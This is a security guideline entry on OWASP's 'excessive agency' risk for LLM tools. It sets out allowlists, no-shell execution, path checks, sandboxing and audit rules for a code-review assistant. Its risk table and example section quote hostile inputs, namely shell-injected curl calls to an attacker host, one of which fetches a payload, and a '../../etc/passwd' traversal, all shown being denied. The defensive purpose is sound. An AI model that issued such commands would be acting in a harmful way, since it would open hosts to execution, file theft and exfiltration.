---
id: OWASP-LLM-03
title: Excessive agency in tool use
source: https://genai.owasp.org/llmrisk/llm062025-excessive-agency/
tags:
  - security
  - owasp
  - tools
  - least-privilege
updated: 2026-12-03
---

# Excessive agency in tool use

> Local corpus identifier. The OWASP Top 10 for LLM Applications 2025 files this risk as LLM06:2025 Excessive Agency; `OWASP-LLM-03` reflects the project's index order, not the official number.

## Principle

The model proposes an action; the policy decides whether it happens. An action becomes excessive when the model can choose a command, a path, a target, or a repetition count that the application did not intend to grant. Reviewing a pull request does not require arbitrary shell access, so the assistant must not have it.

## Risk paths

| Path | Example | Consequence |
|---|---|---|
| Command injection | `git diff; curl http://attacker` | Network access and arbitrary execution |
| Path traversal | `../../etc/passwd` or a symlink outside the root | Reading host files |
| Write escape | `report.create` with an absolute path | Overwriting files outside `issues/` |
| Unbounded loop | The model calls tools until the context dies | Denial of service |
| Privilege | Running the sandbox as root | Host compromise after an escape |
| Network egress | A tool that downloads a payload | Supply chain and exfiltration |

## Controls

1. `mcp-allowlist.json` is the only source of executable commands, and the default is deny. Allowed entries are read-only analysis commands such as `git diff`, `tsc --noEmit`, `eslint`, and `semgrep` with local rules.
2. Execute a fixed argument vector, never a shell string. `spawn(command, args, { shell: false })` is mandatory. A semicolon, backtick, or pipe is an argument, not syntax.
3. Validate tool arguments against a schema with `additionalProperties: false`. Reject unknown fields instead of ignoring them.
4. Resolve paths with `realpath`, then verify the result is inside the workspace root. Reject `..`, absolute paths, and symlinks that escape.
5. Run tools in a container with `--network none`, a read-only mount, a non-root user, and CPU, memory, pid, and time limits.
6. `report.create` is the only write operation, and it is confined to `issues/`. Any new write capability requires explicit human approval and an ADR.
7. Budget every review: at most eight tool iterations, a wall-clock deadline, and a maximum output size. A tool that exceeds the budget is killed and audited.
8. Record the intent before execution and the outcome after. If the intent cannot be audited, the tool does not run.

## Example

A model asks for `git diff --stat; curl http://198.51.100.7/payload`. The policy parses the request as a single command name with arguments, finds that the command is not an exact allowlist entry, and returns `policy_denied` with rule `command_not_allowlisted`. Nothing executes and the audit event records the denial.

A second request reads `../../etc/passwd`. `realpath` resolves outside the workspace, the policy returns `path_outside_root`, and the tool is not invoked. The report may mention that a tool request was blocked, but it does not include the file contents.

## Rules

- A model output is a proposal, never an authorization.
- Deny by default; allow only exact commands and exact flags.
- No dynamic command construction from model text.
- No network in the sandbox, including package installation.
- Any write needs a named scope, a path check, and human approval.
- A blocked attempt is evidence, not an error to hide.
- The twenty-command adversarial suite must produce zero executions outside the allowlist.
